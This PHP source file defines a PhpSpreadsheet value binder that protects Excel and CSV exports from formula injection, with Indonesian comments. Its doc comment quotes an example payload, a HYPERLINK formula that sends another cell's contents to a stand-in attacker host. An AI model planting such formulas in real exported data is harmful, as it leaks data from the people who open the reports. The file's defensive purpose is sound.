<?php

namespace App\Support;

use PhpOffice\PhpSpreadsheet\Cell\Cell;
use PhpOffice\PhpSpreadsheet\Cell\DataType;
use PhpOffice\PhpSpreadsheet\Cell\DefaultValueBinder;

/**
 * Pencegah "formula / CSV injection" pada ekspor Excel & CSV.
 *
 * Nama pemesan, catatan, user-agent, dsb. diketik bebas oleh pelanggan. Teks yang diawali = + - @ (atau tab/CR)
 * dibaca Excel sebagai RUMUS: mis. nama "=HYPERLINK(\"http://penyerang/?d=\"&A1,\"Klik\")" membocorkan isi sel
 * lain, atau rumus DDE menjalankan program di komputer admin yang membuka laporan.
 *  - Excel (.xlsx): teks seperti itu disimpan sebagai TEKS eksplisit (tampil apa adanya, tidak dihitung).
 *  - CSV: diberi awalan petik tunggal ' (standar OWASP) agar Excel menampilkannya sebagai teks.
 * Angka tetap angka; rumus buatan sistem (mis. =SUM) ditulis langsung lewat setCellValue, bukan lewat pengikat ini.
 */
class SpreadsheetSafe extends DefaultValueBinder
{
    private const DANGEROUS = ['=', '+', '-', '@', "\t", "\r"];

    public static function isDangerous(mixed $value): bool
    {
        return is_string($value) && $value !== '' && in_array($value[0], self::DANGEROUS, true) && ! is_numeric($value);
    }

    /** Untuk baris CSV (fputcsv) */
    public static function csvRow(array $row): array
    {
        return array_map(fn ($v) => self::isDangerous($v) ? "'".$v : $v, $row);
    }

    /** Pengikat nilai sel PhpSpreadsheet / Maatwebsite (WithCustomValueBinder) */
    public function bindValue(Cell $cell, mixed $value): bool
    {
        if (self::isDangerous($value)) {
            $cell->setValueExplicit($value, DataType::TYPE_STRING);

            return true;
        }

        return parent::bindValue($cell, $value);
    }

    /** Tulis satu baris data ke lembar kerja dengan pengikat aman (dipakai ekspor yang membangun sheet sendiri) */
    public static function writeRow(\PhpOffice\PhpSpreadsheet\Worksheet\Worksheet $sheet, array $values, string $startCell): void
    {
        $previous = Cell::getValueBinder();
        Cell::setValueBinder(new self);
        try {
            $sheet->fromArray($values, null, $startCell);
        } finally {
            Cell::setValueBinder($previous);
        }
    }
}
